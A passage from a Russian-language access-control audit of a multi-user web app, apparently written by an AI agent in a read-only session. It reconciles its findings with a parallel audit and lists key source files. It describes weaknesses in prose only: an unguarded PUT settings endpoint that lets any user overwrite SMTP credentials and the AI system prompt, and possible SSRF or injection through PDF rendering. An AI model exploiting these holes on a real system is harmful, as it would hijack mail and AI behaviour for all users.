1. **`/api/settings` (мой V1).** Параллельный документ квалифицирует это как 🟡 умеренную проблему **раскрытия информации через GET** (SMTP-хост/порт видны, пароль — нет) и предлагает фикс «скрыть `isSecret`-поля в ответе». Я лично проверил `settingsService.ts:20-38` — `getSettings()` **уже маскирует** `SMTP_PASS` (единственный ключ в `SECRET_KEYS`) как `{configured:true}`, так что чтение действительно не критично. НО ключевая проблема — не в GET, а в **PUT `/api/settings` (settings.ts:16-23), у которого вообще нет admin-гейта** — это позволяет ЛЮБОМУ авторизованному пользователю ПЕРЕЗАПИСАТЬ `SMTP_HOST/USER/PASS` и `AI_SYSTEM_PROMPT` для всей системы. Предложенный в параллельном документе фикс (скрыть secret-поля в ответе) **не закрывает** эту дыру вообще — она про запись, не про чтение. Считаю свою оценку (🔴 критично, из-за PUT) точнее.
2. **PDF-экспорт (`pdf.ts:7-35`)** — параллельный документ помечает это как 🟠 уязвимость («нет проверки, что данные принадлежат DataArea пользователя»). Я лично проверил код: `generatePdf()` получает `events`/`timelines` буквально из тела запроса и никогда не читает БД по этим ID — сервер не подгружает никакие чужие данные, атакующий может отрендерить в PDF только то, что уже сам передал (реальные данные или произвольную выдумку). Реальной утечки чужих данных здесь нет, поэтому я **не считаю это уязвимостью изоляции DataArea** (хотя как отдельное соображение: неотфильтрованный `timelineSvg`/`titleMeta`, передаваемый в Puppeteer, теоретически может быть вектором SSRF/инъекции контента — это отдельная тема, вне рамок текущего аудита по multi-user-доступу).
3. Параллельный документ содержит **готовое предложение схемы** для self-service шаринга (раздел «Часть 2: Новые фичи»): поле `ownerId` на `SysDataAreaTable`, отдельная таблица `SysAccessRequest`, эндпоинты `POST/DELETE /data-areas/:id/share` и `POST /data-areas/:id/request`+`GET/POST /access-requests`. Это полезный стартовый набросок, если решите делать self-service flow (см. раздел 8, вопрос 1) — в моём документе эта идея описана только на уровне концепции, без конкретных названий таблиц/эндпоинтов.

**Рекомендация:** перед началом работы над фиксами свериться с обоими документами; в случае конфликта severity/root-cause — доверять личным построчным проверкам кода (отмечены как «лично проверено» в обоих файлах), а не выводам на уровне текста.

---

## Приложение: быстрая навигация по файлам

| Файл | Что там |
|---|---|
| `apps/api/src/db/schema.ts` | Вся схема БД (257 строк) |
| `apps/api/src/services/permissionService.ts` | Ядро проверки прав (61 строка, приведено целиком выше) |
| `apps/api/src/middleware/authenticate.ts` | JWT-мидлварь |
| `apps/api/src/routes/admin.ts` | Admin API, включая admin-gate (строки 18-33) и user-data-area (355-402) |
| `apps/api/src/routes/{events,timelines,tags,documents,settings}.ts` | CRUD-роуты, см. таблицы в разделе 3 |
| `apps/api/src/services/{events,timelines,tags,documents}Service.ts` | Бизнес-логика, где реально применяются (или не применяются) фильтры по `dataAreaId` |
| `apps/api/src/db/seed.ts` | Сид с демо-данными; строки 99-119 создают записи с `dataAreaId=NULL` (см. V3) |
| `apps/web/src/admin/AdminPage.tsx` | Весь админ-UI; `AreaUsersList` — строки 515-634; `UsersTab.save()` — 58-80 |
| `apps/web/src/components/TopBar.tsx`, `apps/web/src/features/profile/ProfileSheet.tsx` | Селектор текущей области для обычного пользователя |
| `apps/web/src/auth/useCan.ts` | Клиентский хук прав — декоративный, реальная защита только на сервере |
| `docs/GLOSSARY.md` | Глоссарий терминов (DataArea, Permission, Personal Data Area) |
| `.prompts/26-05-25 multiuser interface 01.md` | Исходное ТЗ на multi-user режим (admin-only модель, без self-service) |
| `to-do.md` | Пункты про multi-user отмечены выполненными (строки ~45-47) |
| `test-scenarios/` | Только roundtrip export/import и AI-квоты; multi-user isolation не покрыт тестами |
| `.prompts/04-07-26 data-isolation-audit.md` | Параллельный независимый аудит той же темы (см. раздел 9) — есть готовый набросок схемы для self-service sharing flow |

---

*Документ сгенерирован агентской сессией OpenCode в рамках read-only аудита по запросу пользователя. Изменений в код на момент составления документа не вносилось.*
